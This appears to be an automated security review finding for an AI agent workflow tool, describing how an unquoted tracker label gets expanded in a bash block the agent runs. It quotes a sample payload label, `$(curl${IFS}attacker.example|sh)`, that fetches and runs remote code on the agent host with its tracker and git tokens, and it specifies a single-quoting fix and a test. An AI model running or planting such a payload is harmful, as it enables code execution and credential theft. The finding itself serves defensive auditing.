Verdict: CONCERNS
Failures: 0

<!-- verdict:end -->

# Build Challenge

Lens: Security — auth, secrets, input validation, data exposure, OWASP, data-access policies, tenancy.

## Findings Log

<!-- bkit:task 1 start -->

- [ ] **TASK 1:** A tracker user who can create labels names one `$(curl${IFS}attacker.example|sh)` (Jira edit, Linear member, GitHub triage); each new close re-read pastes it into `{LABEL_FLAGS}` as an unquoted `--label=<name>` in fenced bash, so the close write runs it on the agent host with the run's tracker and git tokens (a plain `good first issue` label splits into stray argv and exits 2 after the work has landed)
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/workflows/bkit-build.md:1390` · **Goal:** unnamed-attacker
  - **DONE WHEN:** Every `{LABEL_FLAGS}` definition this diff adds (`.bkit/core/workflows/bkit-build.md:1390` and `:1526`, `.bkit/core/workflows/bkit-debug.md:922`, `.bkit/core/workflows/bkit-design.md:601`, `.bkit/core/workflows/bkit-plan.md:505`) tells the agent to pass each re-read label as one single-quoted argument (`--label='<name>'`, an embedded `'` written as `'\''`), the way `.bkit/core/engine/audits/templates/auto-route-marker.integration.test.ts:79` already fills it, so a label named `$(id)` or `good first issue` reaches `issues labels --write` as one literal argv entry and nothing in it is expanded (docs/security.md § Trust boundaries "Pass variable arguments as argv"; `.agents/rules.md` **Workflow bash blocks**).
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/workflows/workflow-shape.test.ts` `close next-label snapshots single-quote each label name` fails on the rendered github, linear and jira design, plan, build and debug Close Workflow blocks, whose `{LABEL_FLAGS}` definition before each `issues labels --write --next=` line reads "one `--label=<name>` per `LABELS` entry" with no quoting rule

<!-- bkit:task 1 end -->
